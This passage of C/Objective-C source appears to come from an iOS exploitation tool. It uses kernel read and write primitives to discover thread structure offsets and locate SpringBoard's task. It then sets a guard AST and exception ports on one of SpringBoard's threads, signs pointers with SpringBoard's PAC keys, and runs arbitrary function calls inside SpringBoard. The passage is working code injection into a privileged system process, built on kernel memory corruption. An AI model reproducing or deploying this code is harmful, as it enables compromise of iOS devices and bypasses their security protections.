        if (((prev ^ head) << 8) != 0 || !kp_ok(cand)) continue;
        uint64_t back[3]; if (kr(cand, back, 0x18) || ((back[0] ^ th) & 0xffffffffffull)) continue;
        if (!ntro++) tro = o;
    }
    CHECK(ntro == 1, "offsets: t_tro found %d times below ctid (0x%x)", ntro, ctid);
    CHECK(ctid - tro == 0xd8 || ctid - tro == 0xd0, "offsets: ctid (0x%x) and t_tro (0x%x) are 0x%x apart, a distance not seen before", ctid, tro, ctid - tro);
    uint32_t mtx = tro + 0x20, exc = tro - 0x60; uint64_t lk[2], trop, e3[3]; memcpy(lk, tb + tro - 0x10, 16); memcpy(&trop, tb + tro, 8); memcpy(e3, tb + exc, 24);
    CHECK(((lk[1] ^ head) << 8) == 0, "offsets: list link before t_tro (0x%x) is 0x%llx / 0x%llx, queue head 0x%llx", tro, lk[0], lk[1], head);
    CHECK((*(uint32_t *)(tb + mtx - 8) >> 24) == 0x07, "offsets: state word before the mutex (0x%x) is 0x%08x", mtx, *(uint32_t *)(tb + mtx - 8));
    CHECK(!e3[0] && !e3[1] && !e3[2], "offsets: mach_exc_info (0x%x) is not zero", exc);
    CHECK(kp_ok(trop) && !kr(trop, q, 0x18) && ((q[0] ^ th) & 0xffffffffffull) == 0, "offsets: t_tro (0x%x) does not point back to the thread", tro);
    // jop_pid: {0, rop_pid, jop_pid} in the thread, the same pair side by side in the task
    int jop = -1, nj = 0;
    for (int pass = 0; pass < 2 && jop < 0; pass++) for (int o = pass ? 0x100 : (int)d.i_th_jop; o <= (pass ? 0x300 : (int)d.i_th_jop); o += 8) {
        uint64_t t3[3]; memcpy(t3, tb + o - 16, 24); if (!t3[1] || !t3[2] || t3[1] == t3[2]) continue; int hit = 0;
        for (int k = 0; k + 16 <= KW && !hit; k += 8) hit = !memcmp(kb + k, &t3[1], 16);
        if (hit) { if (jop < 0) jop = o; nj++; } }
    if (!(jop >= 0 && nj == 1)) { uint64_t t3[3]; memcpy(t3, tb + d.i_th_jop - 16, 24); L(@"[INJ] offsets: words at the usual jop_pid place: %016llx %016llx %016llx", t3[0], t3[1], t3[2]); }
    CHECK(jop >= 0 && nj == 1, "offsets: jop_pid not identified (%d candidates)", nj);
    g_first = th;
    d.i_th_ctid = ctid; d.i_th_tro = tro; d.i_th_mutex = mtx; d.i_th_excinfo = exc; d.i_th_jop = (uint32_t)jop; g_off = d;
    CHECK(!(mtx & 7) && !(exc & 7) && !(jop & 7) && !(d.i_th_options & 7), "offsets: a field to be written is not qword aligned");
    L(@"[INJ] offsets found on the device: t_tro 0x%x mutex 0x%x ctid 0x%x exc_info 0x%x jop_pid 0x%x (the rest are the common values)", tro, mtx, ctid, exc, jop);
    return 0;
}
static int bootstrap_main(void) {
    g_t0 = CFAbsoluteTimeGetCurrent(); g_writes = 0; g_kerr = 0;
#if !__has_feature(ptrauth_calls)
    CHECK(0, "the app must be built for arm64e");
#endif
    // iPhone Duo runs its system as arm64e.x1 (CPU subtype 12). A plain arm64e app gets a shared region of its own
    // there, so every address sent to SpringBoard would be wrong (two panics on 2026-12-31): tools/make_fat.sh.
    { extern const struct mach_header_64 _mh_execute_header; char m[32] = {0}; size_t n = sizeof m - 1; sysctlbyname("hw.machine", m, &n, NULL, 0);
      int x1 = (_mh_execute_header.cpusubtype & 0xffffff) == 12;
      CHECK(x1 == !strncmp(m, "iPhone19,", 9), "wrong slice for %s (cpusubtype 0x%x): the signing tool must keep both", m, _mh_execute_header.cpusubtype); }
    uint8_t w[WIN]; uint64_t q[3];
    // This task's port table moves when it grows (port_of): make it grow now, to a size the session will not exceed.
    { enum { NP = 2048 }; static mach_port_t ps[NP]; for (int i = 0; i < NP; i++) if (mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &ps[i])) ps[i] = 0;
      for (int i = 0; i < NP; i++) if (ps[i]) mach_port_mod_refs(mach_task_self(), ps[i], MACH_PORT_RIGHT_RECEIVE, -1); }
    g_task = fc_task(); CHECK(g_task && fc_proc() && g_task > fc_proc() && g_task - fc_proc() < 0x2000, "own task 0x%llx / proc 0x%llx", g_task, fc_proc());
    g_off.o_task_proc = (uint32_t)(g_task - fc_proc());      // proc and task are one allocation
    if (inj_discover()) return -1;
    CHECK(O->i_th_mutex, "no injection offsets");
    // SpringBoard's task: receiver of one of its service ports (the only lookup in this app's port table)
    uint64_t SBT = 0;
    {
    mach_port_t sp = 0; CHECK(bootstrap_look_up(bootstrap_port, "com.apple.frontboard.systemappservices", &sp) == KERN_SUCCESS, "SpringBoard service lookup");
    uint64_t kp = port_of(sp); CHECK(kp, "port table kept moving");
    uint64_t sbspace = fc_strip(k64(kp + O->i_port_receiver)); CHECK(kp_ok(sbspace), "receiver of the SpringBoard service port (0x%llx)", sbspace);
    if (kr(sbspace + O->i_space_table, q, 0x18)) return -1;
    SBT = fc_strip(q[1]); CHECK(kp_ok(SBT) && SBT > O->o_task_proc, "owner of SpringBoard's port space (0x%llx)", SBT); char nm[0x18] = {0}; kr(SBT - O->o_task_proc + O->i_proc_name, nm, 0x18); nm[15] = 0;
    CHECK(!strcmp(nm, "SpringBoard"), "receiver of the service is \"%s\"", nm);
    }
    {   // the thread-port lookup, proven on the main thread before it is trusted (nothing is read through its result here)
        thread_act_array_t acts; mach_msg_type_number_t na = 0; CHECK(task_threads(mach_task_self(), &acts, &na) == KERN_SUCCESS && na, "task_threads");
        uint64_t viaport = thread_of_port(acts[0]);
        for (unsigned i = 0; i < na; i++) mach_port_deallocate(mach_task_self(), acts[i]); vm_deallocate(mach_task_self(), (vm_address_t)acts, na * sizeof(thread_act_t));
        CHECK(viaport && !((viaport ^ g_first) & 0x00ffffffffffffffull), "main thread: port object 0x%llx, queue 0x%llx", viaport, g_first); }
    g_O = own_thread(pthread_self(), &g_Octid); CHECK(g_O && g_Octid, "own kernel thread");
    if ([NSProcessInfo.processInfo.arguments containsObject:@"injoff"]) { L(@"[INJ] injoff: offsets (task - proc 0x%x) and the SpringBoard lookup are fine; stopping before any kernel store of the injection", O->o_task_proc); return -1; }
    // SpringBoard threads, oldest first: the main thread, then the regular threads created at launch. One window per
    // thread holds its list link, thread_ro, state bits, AST word and mutex. The walk stops at the first thread that
    // is not a regular one: workqueue threads come and go, and a freed thread must never be read.
    uint64_t ths[8], tros[8]; static uint8_t tw[8][WIN]; int nth = 0; uint64_t th = k64(SBT + O->i_task_threads); const uint32_t LO = O->i_th_excinfo - 0x20;
    // Soon after boot a workqueue thread can stand among the first threads for a while (2026-11-20 21:11 and 21:13:
    // "1 regular threads", "2 regular threads", 55 s and 75 s after SpringBoard came up). It goes away by itself:
    // the walk is repeated for up to a minute before the bootstrap gives up.
    for (int attempt = 0; attempt < (g_target ? 3 : 31); attempt++) {
        uint32_t stop = 0; int hops = 0; nth = 0; th = k64(SBT + O->i_task_threads);
        while (th && th != SBT + O->i_task_threads && nth < 8) {
            CHECK(kp_ok(th), "thread list link 0x%llx", th);
            if (kr(th + LO, tw[nth], WIN)) return -1; const uint8_t *m = tw[nth] + (O->i_th_mutex - LO);
            if (g_target && ((th ^ (SBT + O->i_task_threads)) & 0xffffffffffull) == 0) break;
            if (g_target && ++hops > 64) break;
            // active bits: 0x07 = active, ipc_active, started. A thread of an ordinary app may also carry 0x08 (fixed
            // scheduling parameters: its main thread) and 0x40 (parked while the app is suspended).
            // SpringBoard: right after a respring such a thread goes away by itself within seconds, so the walk first
            // waits, 8 s. On A15 - A17 phones one stays for good as SpringBoard's second thread (flags 0x0f; seen on
            // iPhone14,7, a 13 Pro Max and, after an earlier injection of the same boot, on a 15 Pro Max): after
            // the 8 s it is stepped over like in an app, at most four of them.
            if (((*(uint32_t *)(m - 8) >> 24) & (g_target ? 0xB7 : 0xFF)) != 0x07) { stop = *(uint32_t *)(m - 8); if (!g_target && (attempt < 4 || ++hops > 4)) break;
                th = *(uint64_t *)(tw[nth] + (O->i_th_tro - 0x10 - LO)); continue; }        // an app: workqueue threads are skipped
            if (g_target) { uint64_t tr[8] = {0}, trp = *(uint64_t *)(tw[nth] + (O->i_th_tro - LO)); int mine = 0;      // the thread must belong to the target
                if (!kp_ok(trp) || kr(trp, tr, 0x40)) return -1; for (int j = 1; j < 8; j++) if (((tr[j] ^ SBT) & 0xffffffffffull) == 0) mine = 1;
                if (((tr[0] ^ th) & 0xffffffffffull) != 0 || !mine) { L(@"[INJ] thread 0x%llx is not one of the target's - walk ends", th); break; } }
            ths[nth] = th; tros[nth] = *(uint64_t *)(tw[nth] + (O->i_th_tro - LO)); th = *(uint64_t *)(tw[nth] + (O->i_th_tro - 0x10 - LO)); nth++;
        }
        if (nth >= (g_target ? 2 : 3)) break;
        if (!g_target && attempt == 0) L(@"[INJ] a thread of another kind stands among SpringBoard's first ones: waiting a few seconds for it to go, please keep the app open");
        if (g_target || attempt % 5 == 4) L(@"[INJ] SpringBoard thread list: %d regular thread(s), then one with flags word 0x%08x - waiting (%d)", nth, stop, attempt + 1);
        if (attempt < (g_target ? 2 : 30)) sleep(2);
    }
    CHECK(nth >= (g_target ? 2 : 3), "SpringBoard thread list (%d regular threads)", nth);
    if (kr(ths[0] + O->i_th_jop - 8, q, 0x18)) return -1; uint64_t jop = q[1];
    STEP("own task 0x%llx; SpringBoard task 0x%llx, %d regular threads, key selector 0x%llx", g_task, SBT, nth, jop);

    // signer
    // An earlier attempt of this run that got past this point left a signer with SpringBoard's keys: it is used again
    // (a second one would sign the same as the first, which the check below takes for a switch that did not happen).
    static uint64_t signer_for;
    if (!g_nopac && signer_for == jop) STEP("signer of the earlier attempt is used again");
    else if (!g_nopac) {
    pthread_t st; pthread_create(&st, NULL, (void *(*)(void *))rc_signer_entry, (void *)g_sg); usleep(100000);
    uint64_t SG = own_thread(st, NULL), J = SG + O->i_th_jop; CHECK(SG, "signer kernel thread");
    uint64_t own = inj_sign(1, 0x180001000ull, 0x1234);
    if (own == 0x180001000ull) {        // what is needed to tell a re-signed app from a device where this fails for another reason
        extern const struct mach_header_64 _mh_execute_header; uint64_t mine[3] = {0}, here = 0x180001000ull; register uint64_t r0 __asm__("x0") = here, r1 __asm__("x1") = 0x1234;
        __asm__(".long 0xdac10020" : "+r"(r0) : "r"(r1));         // pacia x0, x1 on this thread
        kr(g_first + O->i_th_jop - 16, mine, 24); char m[32] = {0}; size_t n = sizeof m - 1; sysctlbyname("hw.machine", m, &n, NULL, 0);
        L(@"[INJ] %s: running slice cpusubtype 0x%x, signed here 0x%llx, by the signer 0x%llx, own key selectors %llx %llx %llx", m, _mh_execute_header.cpusubtype, r0, own, mine[0], mine[1], mine[2]);
    }
    CHECK(own != 0x180001000ull, "this app runs as plain arm64, which cannot work. LiveContainer does that: install the IPA directly. If you did, your signing tool changed the binary: use one that keeps arm64e");
    if (kw("signer key selector", J, jop)) return -1;
    usleep(20000); uint64_t theirs = inj_sign(1, 0x180001000ull, 0x1234); CHECK(theirs && theirs != own, "signer key switch (%llx / %llx)", own, theirs); signer_for = jop;
    }
    g_pump_sign = sign_fn;

    // dummy thread (sleeps forever), exception ports
    pthread_t dt; pthread_create(&dt, NULL, pause_main, NULL); g_dport = pthread_mach_thread_np(dt); usleep(200000); g_D = own_thread(dt, NULL); CHECK(g_D, "dummy kernel thread");
    CHECK(mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &g_E1) == 0 && mach_port_insert_right(mach_task_self(), g_E1, g_E1, MACH_MSG_TYPE_MAKE_SEND) == 0, "port");

    // a SpringBoard thread to borrow: regular thread (not the main one), nothing pending, clean mutex (from the windows
    // read above). The thread must also run soon: its first 0x80..0x100 bytes (scheduler state) are sampled until one
    // of the usable threads has moved.
    uint64_t X = 0, X_tro = 0; static uint8_t snap[8][WIN]; int usable[8] = {0}, nus = 0;
    // target mode: the target sleeps in the background (suspended: AST_APC, 0x20, is pending on its threads) and the main
    // thread is the one sure to run when the app is opened again
    const uint32_t apc = g_target ? 0x60 : 0;        // seen on every sleeping thread of a suspended app: 0x60
    for (int i = g_target ? 0 : 1; i < nth; i++) { const uint8_t *m = tw[i] + (O->i_th_mutex - LO), *info = tw[i] + 0x20; static const uint8_t z[24];
        usable[i] = !memcmp(info, z, 24) && !(*(uint32_t *)(m - 4) & ~apc) && !*(uint32_t *)(m + 4) && !*(uint64_t *)(m + 8) && (*(uint32_t *)m >> 24) == 0x22 ? 2 : 0; nus += usable[i] != 0; }
    if (g_target) for (int i = 0; i < nth; i++) { const uint8_t *m = tw[i] + (O->i_th_mutex - LO), *info = tw[i] + 0x20; NSMutableString *h = [NSMutableString string];
        for (int j = -12; j < 16; j++) [h appendFormat:@"%02x%s", m[j], (j & 3) == 3 ? " " : ""];
        L(@"[INJ]   thread %d 0x%llx usable %d: exc info %016llx %016llx %016llx; mutex-12.. %@", i, ths[i], usable[i], *(uint64_t *)info, *(uint64_t *)(info + 8), *(uint64_t *)(info + 16), h); }
    CHECK(nus, "no usable SpringBoard thread right now - try again");
    if (g_target && !g_live) {       // which thread: one that surely runs when the app is opened again, told by its name (kept in the thread's own memory)
        static uint8_t el[0x7e0]; int best = 0;
        for (int i = 1; i < nth; i++) { char name[48] = {0}; int bl = 0;
            if (kr(ths[i], el, sizeof el)) return -1;
            for (int o = 0x480, run = 0; o < (int)sizeof el; o++) { int pr = el[o] >= 0x20 && el[o] < 0x7f;
                if (pr) run++; else { if (!el[o] && run >= 6 && run > bl && run < 48) { bl = run; memcpy(name, el + o - run, run); name[run] = 0; } run = 0; } }
            int score = !usable[i] || usable[i] != 2 ? 0 : strstr(name, ".ui") ? 5 : strstr(name, "raster") ? 4 : strstr(name, "eventfetch") ? 3 : strstr(name, "flutter") ? 2 : 1;
            L(@"[INJ]   thread %d \"%s\" usable %d score %d", i, name, usable[i], score);
            if (score > best) { best = score; X = ths[i]; X_tro = tros[i]; }
            if (score && g_ncand < 7) { g_candX[g_ncand] = ths[i]; g_candT[g_ncand++] = tros[i]; } }
        CHECK(X, "no thread of the target can take the single AST write right now - close and reopen the target, then try again"); }
    const int s0 = g_live ? 0 : 1;
    for (int i = s0; i < nth && !X && (!g_target || g_live); i++) if (usable[i] && kr(ths[i] + 0x80, snap[i], WIN)) return -1;
    for (int round = 0; round < 25 && !X; round++) {
        usleep(700000); int pick = 0;
        for (int i = s0; i < nth; i++) { if (!usable[i]) continue; if (kr(ths[i] + 0x80, w, WIN)) return -1;
            if (memcmp(w, snap[i], 0x80) && usable[i] > pick) { pick = usable[i]; X = ths[i]; X_tro = tros[i]; if (g_live) L(@"[INJ] target thread %d moved", i); }
            memcpy(snap[i], w, WIN); }
    }
    if (!X && g_live && usable[0]) { X = ths[0]; X_tro = tros[0]; L(@"[INJ] no thread moved; taking the main thread"); }
    if (!X) for (int i = 1; i < nth && !X; i++) if (usable[i] == 2) { X = ths[i]; X_tro = tros[i]; L(@"[INJ] no thread moved; taking an idle one"); }
    CHECK(X, "no usable SpringBoard thread right now - try again");
    g_X = X; STEP("signer ready; borrowing SpringBoard thread 0x%llx", X);

    // target mode: every candidate thread is armed (which of them runs first after the app is opened is not known);
    // the first to raise its exception is used, the others get their state back unchanged
    for (int ci = 0; ci < (g_target && !g_live ? g_ncand : 1); ci++) {
    if (g_target && !g_live) { X = g_candX[ci]; X_tro = g_candT[ci]; g_X = X; }
    int sw = swap_ports(X_tro, EXC_MASK_BAD_ACCESS | EXC_MASK_GUARD, g_E1, EXCEPTION_STATE | MACH_EXCEPTION_CODES);
    if (sw) { if (g_inj_armed) break; return -1; }
    STEP("exception ports of that thread point to this app");

    // guard AST (type 7): exception info first, then the AST bit (AST_MACH_EXCEPTION, bit 12 of the word before the
    // mutex). The qword there is {three bytes, active bits, AST word}: setting a bit of the AST word raises its value,
    // so it goes in with one atomic store while the thread may be running.
    { uint64_t M = X + O->i_th_mutex, E = X + O->i_th_excinfo, lo = E - 0x20; static const uint8_t z[24];
      if (kr(lo, w, WIN)) return -1; const uint8_t *m = w + (M - lo);
      CHECK(!memcmp(w + 0x20, z, 24) && !(*(uint32_t *)(m - 4) & ~apc) && !*(uint32_t *)(m + 4), "thread changed meanwhile");
      if (kw("exception info", E, 23) || kw("exception code", E + 8, 0xE000000000dbba00ull)) return -1;
      uint64_t a8[2]; if (kr(M - 8, a8, 16)) return -1;
      CHECK(!((a8[0] >> 32) & ~(uint64_t)apc) && !(a8[1] >> 32), "AST word / mutex changed (0x%llx 0x%llx)", a8[0], a8[1]);
      g_writes++; if (fc_kwrite64("AST", M - 8, a8[0] | (0x1000ull << 32), 1)) return -1; }      // the thread may consume the AST at once
    if (g_target && !g_live) { g_inj_armed++; STEP("target thread 0x%llx armed (%d of %d)", X, ci + 1, g_ncand); }
    }
    if (g_target && !g_live) { STEP("target threads armed: the next return to user mode raises an exception to this app; no kernel access is needed from here on"); return 2; }
    int got = 0; for (int i = 0; i < 30 && !got; i++) got = !exc_recv(g_E1, &g_cur, sizeof g_cur, 3000);
    if (!got && g_target) { uint8_t d[WIN]; if (!kr(X + O->i_th_excinfo - 0x20, d, WIN)) { const uint8_t *dm = d + 0x20 + (O->i_th_mutex - O->i_th_excinfo);
        L(@"[INJ] after 90 s: exc info %016llx %016llx, AST word 0x%x, mutex 0x%x 0x%x", *(uint64_t *)(d + 0x20), *(uint64_t *)(d + 0x28), *(uint32_t *)(dm - 4), *(uint32_t *)dm, *(uint32_t *)(dm + 4)); } }
    CHECK(got, "no exception from SpringBoard within 90 s");
    CHECK(g_cur.exc == EXC_GUARD && ((uint64_t)g_cur.code[0] >> 61) == 7, "unexpected first exception %d %llx", g_cur.exc, g_cur.code[0]);
    if (g_target && (int)(g_cur.st.flags & 1) != g_nopac) { g_orig = g_cur.st; int e = slow_reply(&g_orig);
        CHECK(0, "the target's thread state has flags 0x%x: %s (thread sent back unchanged: %d)", g_cur.st.flags, g_nopac ? "it is an arm64e process - run without nopac" : "it is an arm64 process - run with nopac", e); }
    g_orig = g_cur.st; g_csp = ((g_orig.sp & USTRIP) - 0x1000) & ~0xfull;
    STEP("first exception received (pc 0x%llx)", g_orig.pc & USTRIP);

    // slow calls: scratch page with the path of the first shared file, then pump A on the main queue
    int rc = -1; uint64_t r = 0, a[8];
    do {
        memset(a, 0, 64); if (slow_call(pump_sym("getpid"), a, &g_inj_sbpid)) break;
        STEP("getpid() inside SpringBoard: %llu", g_inj_sbpid);
        uint64_t m[8] = { 0, 0x4000, 3, 0x1002, ~0ull, 0 }; uint64_t A = 0; if (slow_call(pump_sym("mmap"), m, &A) || !A || A == ~0ull) break;
        if (g_target) {       // the shared file lies in the target's own container (its sandbox lets it open nothing else)
            char pth[192] = {0}; snprintf(pth, sizeof pth - 8, "%s/tmp/rl", g_tdir.fileSystemRepresentation); int bad = 0;
            for (size_t i = 0; i <= strlen(pth) && !bad; i += 4) { uint32_t v; memcpy(&v, pth + i, 4); uint64_t ww[8] = { A + i, v, 1 }; bad = slow_call(pump_sym("wmemset"), ww, &r); }
            if (bad || pump_local_create(&g_pumpA, pth, "main")) break;
        } else {
        uint64_t w1[8] = { A, 0x706d742f, 1 }, w2[8] = { A + 4, 0x006c722f, 1 };         // "/tmp" "/rl\0"
        if (slow_call(pump_sym("wmemset"), w1, &r) || slow_call(pump_sym("wmemset"), w2, &r)) break;
        if (pump_local_create(&g_pumpA, "/private/var/tmp/rl", "main")) break;
        }
        g_slowerr = 0; if (pump_build(&g_pumpA, slow_caller, NULL, A, pump_sym("_dispatch_main_q")) || g_slowerr) break;
        if (!g_target) { uint64_t pid2 = pump_call(&g_pumpA, pump_fn("getpid"), 0); if (pid2 != g_inj_sbpid) { L(@"[INJ] pump A test: %llu", pid2); break; } }       // target mode: the borrowed thread may be the main thread - the channel is tried after it got its state back
        rc = 0;
    } while (0);
    int rr = slow_restore(); STEP("pump on the main queue %s (%d slow calls); borrowed thread %s", rc ? "FAILED" : "works", g_slow, rr ? "NOT restored" : "restored");
    if (rc || rr) return -1;

    CHECK((uint32_t)pump_call(&g_pumpA, pump_fn("pthread_main_np"), 0) == 1, "the pump is not on SpringBoard's main thread");
    STEP("call channel ready (%d kernel read errors)", g_kerr);
    g_inj_ready = 1; return 0;
}

// ---------------- loopback mode ----------------
static uint64_t local_caller(void *ctx, uint64_t fn, const uint64_t a[8], int retain) {
    uint64_t (*f)(uint64_t, uint64_t, uint64_t, uint64_t, uint64_t, uint64_t, uint64_t, uint64_t) = (void *)sign_local(1, fn & USTRIP, 0);
    uint64_t r = f(a[0], a[1], a[2], a[3], a[4], a[5], a[6], a[7]); if (retain && r) CFRetain((CFTypeRef)r); return r;
}
// Same machinery, aimed at this app: the pump on its own main queue.
int inject_local(void) {
    g_inj_local = 1; g_pump_sign = sign_fn; g_t0 = CFAbsoluteTimeGetCurrent(); g_inj_sbpid = (uint64_t)getpid();
    static char pa[256]; snprintf(pa, sizeof pa, "%s/rl", NSTemporaryDirectory().fileSystemRepresentation);
    if (pump_local_create(&g_pumpA, pa, "main") || pump_build(&g_pumpA, local_caller, NULL, (uint64_t)pa, pump_sym("_dispatch_main_q"))) return -1;
    CHECK((uint32_t)pump_call(&g_pumpA, pump_fn("pthread_main_np"), 0) == 1, "local pump");
    L(@"[INJ] loopback mode ready (the pump runs inside this app)"); g_inj_ready = 1; return 0;
}
